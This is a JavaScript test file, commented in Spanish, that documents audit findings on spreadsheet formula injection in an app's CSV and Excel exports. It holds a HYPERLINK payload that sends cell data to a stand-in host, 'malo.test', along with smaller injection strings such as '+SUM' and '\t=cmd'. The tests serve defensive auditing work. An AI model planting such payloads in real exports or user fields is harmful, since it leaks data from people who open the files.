/**
 * AREA 5 — Exportaciones y datos del usuario.
 *
 * Demuestra, con pruebas que no fallan, los hallazgos de inyección de
 * fórmulas en las exportaciones (docs/AUDITORIA.md, A-040).
 */
import { describe, expect, it } from 'vitest';
import { rejectedToCsv } from '../../js/offline/ledger.js';
import { STORAGE_KEYS } from '../../js/config.js';

/** localStorage en memoria. */
function installLocalStorage() {
  const store = new Map();
  globalThis.localStorage = {
    getItem: (key) => (store.has(key) ? store.get(key) : null),
    setItem: (key, value) => store.set(key, String(value)),
    removeItem: (key) => store.delete(key),
    clear: () => store.clear(),
    key: (index) => Array.from(store.keys())[index] ?? null,
    get length() {
      return store.size;
    },
  };
  return store;
}

describe('A-040 · inyección de fórmulas en CSV', () => {
  it('demuestra fallo conocido: el CSV de rechazados deja pasar fórmulas', () => {
    installLocalStorage();
    const payload = '=HYPERLINK("http://malo.test/?x="&A1,"clic")';
    localStorage.setItem(STORAGE_KEYS.pendingLogs, JSON.stringify([{
      id: '11111111-1111-4111-8111-111111111111',
      state: 'rejected',
      personId: payload,
      action: 'ENTRADA',
      origin: 'manual',
      clientTs: 1700000000000,
      deviceId: 'device-1',
      errorCode: payload,
      createdAt: 1700000000000,
    }]));

    const csv = rejectedToCsv();
    const firstDataRow = csv.split('\n')[1];
    // La celda empieza por "=" (dentro de comillas): Excel y LibreOffice
    // la evalúan como fórmula al abrir el archivo.
    expect(firstDataRow.startsWith('"=')).toBe(true);
    // Las comillas internas del payload se duplican (escape CSV correcto),
    // pero el "=" inicial se conserva: el vector de fórmula sigue completo.
    expect(firstDataRow).toContain('HYPERLINK(');
    // Neutralización esperada (hoy NO se aplica): prefijo ' y sin "=" inicial.
    expect(firstDataRow.startsWith('"\'')).toBe(false);
  });
});

describe('A-041 · hojas de Excel con textos de usuario', () => {
  it('demuestra fallo conocido: la exportación de asistencia entrega el texto tal cual', async () => {
    const { toRows } = await import('../../js/export.js');
    const logs = [{
      id: '1',
      personId: 'HEPA-101',
      personName: '+SUM(1+1)',
      personRole: '@SUM(1+1)',
      action: 'ENTRADA',
      origin: 'manual',
      clientTs: 1700000000000,
      dayKey: '2026-01-15',
    }];
    const rows = toRows(logs, () => ({ permisos: '-2+3', incapacidades: '\t=cmd' }));
    // Cada celda problemática sale sin neutralizar.
    expect(rows[0][3]).toBe('+SUM(1+1)');
    expect(rows[0][4]).toBe('@SUM(1+1)');
    expect(rows[0][7]).toBe('-2+3');
    expect(rows[0][8]).toBe('\t=cmd');
  });
});
